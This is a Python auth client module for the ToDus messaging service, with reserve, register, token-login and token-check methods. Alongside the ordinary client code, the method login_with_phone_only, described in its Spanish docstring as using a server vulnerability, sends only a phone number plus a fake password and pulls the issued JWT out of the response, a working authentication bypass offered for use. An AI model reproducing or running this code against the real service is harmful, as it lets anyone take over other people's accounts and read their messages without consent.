# todusx/auth.py
"""Auth REST a auth.todus.cu (reserve / register / login / login_with_phone_only)."""
import base64
import json
import time
import requests

from ._proto import enc_str, dec_proto, dec_str, varint

AUTH_BASE = "https://auth.todus.cu/"
PROTO_CT = "application/x-protobuf"


def _log(tag, msg=""):
    print(f"[{tag}] {msg}")


def _jwt_payload(token: str) -> dict:
    parts = token.split(".")
    if len(parts) < 2:
        return {}
    pad = "=" * (-len(parts[1]) % 4)
    try:
        return json.loads(base64.urlsafe_b64decode(parts[1] + pad))
    except Exception:
        return {}


def _sf(field: int, value: str) -> bytes:
    d = value.encode()
    return bytes([(field << 3) | 2]) + varint(len(d)) + d


class ToDusAuth:
    def __init__(self, app_version="2.1.1", verbose=False):
        self.app_version = app_version
        self.verbose = verbose
        self.session = requests.Session()
        self.session.headers.update({
            "Content-Type": PROTO_CT,
            "Accept": PROTO_CT,
            "User-Agent": f"ToDus/{app_version} (Android)",
        })
        self.token = ""
        self.expire_time = 0
        self.username = ""
        self.passwd = ""

    # ── helpers ──
    def _post(self, path, body):
        r = self.session.post(AUTH_BASE + path, data=body, timeout=30)
        if self.verbose:
            _log("AUTH", f"POST {path} status={r.status_code}")
        return r

    # ── endpoints ──
    def reserve(self, username, client_token=""):
        body = enc_str(1, username) + enc_str(2, client_token)
        return self._post("v2/auth/users.reserve", body)

    def register(self, username, code, client_token=""):
        body = enc_str(1, username) + enc_str(2, client_token) + enc_str(3, code)
        r = self._post("v2/auth/users.register", body)
        if r.status_code != 200:
            return {"error": r.status_code, "body": r.text}
        f = dec_proto(r.content)
        passwd = dec_str(f, 1)
        self.passwd = passwd
        self.username = username
        return {"passwd": passwd}

    def login(self, username, passwd):
        """Login con username + passwd (del register) → JWT."""
        body = (
            enc_str(1, username)
            + enc_str(2, passwd)
            + enc_str(3, self.app_version)
        )
        r = self._post("v2/auth/token", body)
        if r.status_code != 200:
            return {"success": False, "http": r.status_code, "body": r.text}
        f = dec_proto(r.content)
        ok = bool(f.get(1, 0))
        self.token = dec_str(f, 2) if ok else ""
        self.expire_time = int(f.get(3, 0))
        self.username = username
        self.passwd = passwd
        return {"success": ok, "token": self.token, "expire_time": self.expire_time}

    def login_with_phone_only(self, username):
        """Login SOLO con el número de teléfono (vulnerabilidad del server)."""
        headers = {
            "content-type": "application/octet-stream",
            "user-agent": "ToDus 2.1.1",
        }
        body = _sf(1, username) + _sf(2, "fake1234567890abcdef12345678")
        r = self.session.post(AUTH_BASE + "v2/auth/token",
                              data=body, headers=headers, timeout=30)
        if r.status_code != 200:
            return {"success": False, "http": r.status_code, "body": r.text}
        import re
        m = re.search(rb"eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+", r.content)
        if not m:
            return {"success": False, "error": "token not found"}
        self.token = m.group().decode()
        p = _jwt_payload(self.token)
        self.expire_time = p.get("exp", 0)
        self.username = username
        return {"success": True, "token": self.token, "expire_time": self.expire_time}

    def token_is_valid(self, margin=300):
        return bool(self.token) and (time.time() + margin < self.expire_time)

    def jwt_phone(self):
        return _jwt_payload(self.token).get("username", self.username)